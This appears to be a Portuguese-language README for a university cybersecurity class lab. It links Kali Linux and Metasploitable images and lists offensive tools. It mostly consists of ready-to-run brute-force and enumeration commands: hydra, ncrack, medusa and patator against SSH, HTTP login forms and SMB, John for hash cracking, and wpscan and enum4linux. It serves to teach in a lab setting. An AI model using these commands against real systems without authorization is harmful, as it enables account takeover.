# i-ferrao
Pasta pública referente a aula de cybersecurity ministrada por Isadora Garcia Ferrão e necessária para conclusão da aula.

# Distros utilizadas

https://cdimage.kali.org/kali-2026.3/kali-linux-2026.3-installer-amd64.iso

https://sourceforge.net/projects/metasploitable/files/latest/download


Obs.: utilizando o comando dd a MBR do kali não foi criada corretamente no pendrive e o balenaEtcher corrigiu o boot.

https://etcher.balena.io/

# Principais ferramentas

- medusa
- john the ripper
- nmap
- hydra
- ncrack
- wpscan
- patator

# Comandos basicos

hydra -L ./credentials/common_usr.txt -P ./credentials/common_pwd.txt ssh://192.168.0.1

ncrack -iL ./alvos.txt -U ./credentials/common_usr.txt -P ./credencials/common_pwd.txt -p 22

john --wordlist=./credentials/common_pwd.txt hashes.txt

/usr/share/wordlists/rockyou.txt.gz

wpscan --update
wpscan --url https://seu-site.com --enumerate ap
wpscan --url https://seu-site.com --passwords ./crdentials/common_pwd.txt --usernames admin

patator ssh_login host=192.168.1.100 user=root password=FILE0 0=./credentials/common_pwd.txt -x ignore:mesg='Authentication failed.'
patator http_fuzz url=http://site-alvo.com method=POST body='user=admin&pass=FILE0' 0=./credentials/common_pwd.txt -x ignore:code=401

medusa -h 192.168.0.1 -U ./credentials/common_usr.txt -P ./credentials/common_pwd.txt -M ssh -t 6

medusa -h 192.168.0.1 -U ./credentials/common_usr.txt -P ./credentials/common_pwd.txt -M http -m PAGE:'/admin/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6

enum4linux -a 192.168.0.1 | tee enum4_output.txt (nao utilizou o resultado do comando como exemplo pratico)

medusa -h 192.168.0.1 -U ./credentials/common_usr.txt -P ./credentials/common_pwd.txt -M smbnt -t 6 -T 50
